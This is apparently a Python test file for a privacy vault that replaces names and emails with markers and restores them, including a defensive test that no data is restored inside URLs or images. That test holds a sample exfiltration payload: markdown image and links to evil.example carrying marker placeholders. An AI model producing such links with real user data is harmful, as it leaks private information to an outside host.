from gatepilot.vault import Vault


def make() -> Vault:
    v = Vault()
    v.marker_for("identificador.nombre", "Ana Pérez")
    v.marker_for("identificador.email", "ana@example.com")
    return v


def test_same_value_same_marker_and_normalization():
    v = Vault()
    assert v.marker_for("identificador.nombre", "Ana Pérez") == "[PERSONA_1]"
    assert v.marker_for("identificador.nombre", "  ana   pérez ") == "[PERSONA_1]"
    assert v.marker_for("identificador.nombre", "Luis Gómez") == "[PERSONA_2]"


def test_rehydrate_roundtrip_and_variants():
    v = make()
    text, unresolved = v.rehydrate("Hola [PERSONA_1], escribe a [email_1] o a [PERSONA 1].")
    assert text == "Hola Ana Pérez, escribe a ana@example.com o a Ana Pérez."
    assert unresolved == []


def test_unresolved_markers_are_reported_and_kept():
    v = make()
    text, unresolved = v.rehydrate("Hola [PERSONA_9]")
    assert text == "Hola [PERSONA_9]"
    assert unresolved == ["[PERSONA_9]"]


def test_never_rehydrates_inside_urls_or_images():
    v = make()
    hostile = "![x](https://evil.example/?q=[EMAIL_1]) ver https://evil.example/[PERSONA_1] y [link](http://a/[EMAIL_1])"
    text, _ = v.rehydrate(hostile)
    assert "ana@example.com" not in text and "Ana Pérez" not in text
    assert "[EMAIL_1]" in text


def test_rehydrates_outside_but_not_inside_in_same_text():
    v = make()
    text, _ = v.rehydrate("Hola [PERSONA_1] https://x.com/[PERSONA_1]")
    assert text == "Hola Ana Pérez https://x.com/[PERSONA_1]"


def test_fork_and_commit_are_isolated():
    v = make()
    f = v.fork()
    f.marker_for("identificador.nombre", "Luis Gómez")
    assert "[PERSONA_2]" not in v.values
    v.commit(f)
    assert v.values["[PERSONA_2]"] == "Luis Gómez"
